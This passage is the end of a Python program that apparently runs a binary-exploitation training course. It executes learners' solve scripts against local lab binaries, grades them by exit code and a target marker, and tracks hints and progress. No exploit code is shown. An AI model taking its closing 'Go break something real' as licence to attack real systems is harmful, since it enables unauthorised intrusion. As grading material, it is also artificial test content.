        r"core dumped|stopped with exit code -",
        output,
        re.IGNORECASE,
    ):
        return (
            "Crash/EOF",
            (
                "The exit status or captured output reports a crash or EOF. "
                "The exact faulting stage is not established by this result alone."
            ),
        )
    if returncode == 0:
        return (
            "Missing target marker",
            (
                f"The solver exited 0, but {lesson.marker} was not observed. "
                "A clean solver exit alone is not target proof."
            ),
        )
    return (
        "Solver failure",
        (
            "The solver exited nonzero, but its output does not match a more specific diagnostic. "
            "No further cause is inferred."
        ),
    )


def check_lesson(lesson: Lesson) -> bool:
    progress = load_progress()
    was_complete = lesson.name in progress["completed"]
    select_lesson(progress, lesson)
    script = WORK / lesson.name / "solve.py"
    binary = ROOT / "labs/bin" / lesson.binary
    if not script.exists():
        status("FAIL", f"No solve script yet: {script}")
        status("NEXT", f"Run: python3 tutorial.py start {lesson.name}")
        return False
    if not binary.exists():
        status("FAIL", f"Missing target: {binary}")
        status("NEXT", f"Run: make -C labs {binary.relative_to(ROOT / 'labs')}")
        return False

    env = dict(os.environ, PWN_LAB_BINARY=str(binary), PWNLIB_NOTERM="1")
    if lesson.name in {"ret2libc", "capstone"}:
        env["PWN_LAB_LIBC"] = local_libc(binary)

    progress = load_progress()
    state = progress["lessons"][lesson.name]
    state["attempts"] += 1
    save_progress(progress)
    status("RUN", f"Attempt {state['attempts']}: {script} against {binary.name}; timeout={SOLVER_TIMEOUT}s.")
    try:
        result = subprocess.run(
            [sys.executable, str(script)], check=False, cwd=ROOT, env=env,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, errors="replace", timeout=SOLVER_TIMEOUT,
        )
    except subprocess.TimeoutExpired as error:
        output = error.stdout or ""
        if isinstance(output, bytes):
            output = output.decode("utf-8", errors="replace")
        status(
            "FAIL",
            f"Timeout after {SOLVER_TIMEOUT} seconds; no zero solver exit was observed. "
            "The captured result does not establish where execution stopped.",
        )
        print_solver_output(output)
        status(
            "NEXT",
            f"In {script}, temporarily set context.log_level = \"debug\" and inspect "
            "the last send/receive exchange before changing the payload.",
        )
        status("SAVE", f"Attempt {state['attempts']} recorded; progress is intact.")
        return False

    passed = result.returncode == 0 and lesson.marker in result.stdout
    if passed:
        progress = load_progress()
        progress["completed"] = sorted(set(progress["completed"]) | {lesson.name})
        save_progress(progress)
        status("PASS", f"Solver exit=0; observed target marker {lesson.marker}.")
        status("PROOF", lesson.proof)
        if was_complete:
            status("REPLAY", f"{lesson.name} was already complete; replay confirmed, with no new capability unlock.")
        else:
            status("UNLOCK", f"New primitive in your kit: {lesson.capability}.")
        status("SAVE", f"Attempt {state['attempts']} and completion saved; course {len(progress['completed'])}/{len(LESSONS)}.")
        if len(progress["completed"]) == len(LESSONS):
            status("MAP", "That's all six. Every target printed its marker. Go break something real.")
        elif upcoming := following_lesson(lesson):
            status("NEXT", f"Preview {upcoming.name}: {upcoming.capability}. {upcoming.task}")
            print(f"       Run 'guide {upcoming.name}' to inspect it or 'next' to select it.")
        else:
            status("NEXT", next_goal(progress))
        return True

    category, explanation = diagnose_failure(lesson, result.returncode, result.stdout)
    marker_state = "observed" if lesson.marker in result.stdout else "not observed"
    status("FAIL", f"{category}: solver exit={result.returncode}; target marker {lesson.marker} {marker_state}.")
    print(explanation)
    print_solver_output(result.stdout)
    status("NEXT", lesson.inspection)
    status("SAVE", f"Attempt {state['attempts']} recorded; existing completions and solve.py are unchanged.")
    return False


def show_hints(lesson: Lesson, reveal_all: bool = False) -> None:
    progress = load_progress()
    state = select_lesson(progress, lesson)
    if reveal_all:
        state["hints"] = len(lesson.hints)
        save_progress(progress)
        status("HINT", f"All hints for {lesson.name}:")
        for index, hint in enumerate(lesson.hints, 1):
            print(f"  {index}. {hint}")
        status("SAVE", f"Hint progress saved: {state['hints']}/{len(lesson.hints)} revealed.")
        return
    if state["hints"] >= len(lesson.hints):
        status("HINT", f"All {len(lesson.hints)} hints for {lesson.name} are already revealed.")
        print(f"Use 'hint {lesson.name} --all' to review them together.")
        return
    state["hints"] += 1
    save_progress(progress)
    status("HINT", f"Hint {state['hints']}/{len(lesson.hints)} for {lesson.name}:")
    print(lesson.hints[state["hints"] - 1])
    status("SAVE", f"Hint progress saved: {state['hints']}/{len(lesson.hints)} revealed.")


class Workshop(cmd.Cmd):
    intro = ""
    # readline must not count the color escapes toward the prompt width, or
    # line editing wraps wrong; \001..\002 mark them zero-width. Plain on a pipe.
    if "NO_COLOR" not in os.environ and sys.stdout.isatty():
        prompt = "\001\033[36m\002pwn>\001\033[0m\002 "
    else:
        prompt = "pwn> "

    @staticmethod
    def _lesson(argument: str) -> Lesson | None:
        name = argument.strip() or current_lesson().name
        lesson = BY_NAME.get(name)
        if lesson is None:
            print(f"Unknown lesson {name!r}. Choose from: {', '.join(BY_NAME)}")
        return lesson

    def do_list(self, argument: str) -> None:
        """List lessons, guided steps, hints, attempts, and completion."""
        list_lessons()

    def do_map(self, argument: str) -> None:
        """Show the course map; alias for list."""
        list_lessons()

    def do_guide(self, argument: str) -> None:
        """Resume a guided lesson: guide [ret2win]"""
        if lesson := self._lesson(argument):
            guide_lesson(lesson)

    def do_step(self, argument: str) -> None:
        """Advance or choose a guided step: step [NUMBER|back]"""
        change_step(argument)

    def do_show(self, argument: str) -> None:
        """Show a lesson: show ret2win"""
        if lesson := self._lesson(argument):
            show_lesson(lesson)

    def do_start(self, argument: str) -> None:
        """Create an editable starter: start ret2win [--force]"""
        parts = argument.split()
        force = "--force" in parts
        names = [part for part in parts if part != "--force"]
        if len(names) > 1:
            print("Usage: start [LESSON] [--force]")
            return
        if lesson := self._lesson(names[0] if names else ""):
            start_lesson(lesson, force=force)

    def do_check(self, argument: str) -> None:
        """Run a solve script against its real lab: check ret2win"""
        if lesson := self._lesson(argument):
            check_lesson(lesson)

    def do_hint(self, argument: str) -> None:
        """Reveal one hint, or all: hint ret2win [--all]"""
        parts = argument.split()
        reveal_all = "--all" in parts or "all" in parts
        names = [part for part in parts if part not in {"--all", "all"}]
        if len(names) > 1:
            print("Usage: hint [LESSON] [--all]")
            return
        if lesson := self._lesson(names[0] if names else ""):
            show_hints(lesson, reveal_all=reveal_all)

    def do_next(self, argument: str) -> None:
        """Move to the following lesson and initialize it if needed."""
        next_lesson()

    def default(self, line: str) -> None:
        command = line.split(maxsplit=1)[0]
        commands = sorted(
            name[3:] for name in dir(self)
            if name.startswith("do_") and name != "do_EOF"
        )
        matches = difflib.get_close_matches(command, commands, n=1, cutoff=0.55)
        status("INFO", f"No command called {command!r}.")
        if matches:
            status("NEXT", f"Did you mean {matches[0]!r}? 'help' lists them all.")
        else:
            status("NEXT", "Type 'help' to see what this thing understands.")

    def do_quit(self, argument: str) -> bool:
        """Exit the workshop."""
        return True

    def do_EOF(self, argument: str) -> bool:
        print()
        return True


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    subparsers = parser.add_subparsers(dest="command")
    subparsers.add_parser("list", help="list lessons and progress")
    subparsers.add_parser("map", help="show the course map (alias for list)")
    subparsers.add_parser("next", help="move to the following lesson")
    step_parser = subparsers.add_parser("step", help="advance or choose a guided step")
    step_parser.add_argument("number", nargs="?", help="step number or 'back'")
    for name in ("guide", "show", "start", "check", "hint"):
        command = subparsers.add_parser(name, help=f"{name} a lesson")
        command.add_argument("lesson", nargs="?", choices=BY_NAME)
        if name == "start":
            command.add_argument("--force", action="store_true", help="replace an existing solve script")
        if name == "hint":
            command.add_argument("--all", action="store_true", help="reveal and review every hint")
    args = parser.parse_args()

    if args.command is None:
        print(banner())
        list_lessons()
        status("INFO", "'guide' picks up where you left off. 'map' shows the board. 'help' lists the rest.")
        Workshop().cmdloop(intro="")
        return 0
    if args.command in {"list", "map"}:
        list_lessons()
        return 0
    if args.command == "next":
        next_lesson()
        return 0
    if args.command == "step":
        change_step(args.number or "")
        return 0

    lesson = BY_NAME.get(args.lesson) if args.lesson else current_lesson()
    assert lesson is not None  # argparse choices or current_lesson guarantee this.
    if args.command == "guide":
        guide_lesson(lesson)
        return 0
    if args.command == "show":
        show_lesson(lesson)
        return 0
    if args.command == "hint":
        show_hints(lesson, reveal_all=args.all)
        return 0
    if args.command == "start":
        start_lesson(lesson, force=args.force)
        return 0
    return 0 if check_lesson(lesson) else 1


if __name__ == "__main__":
    raise SystemExit(main())
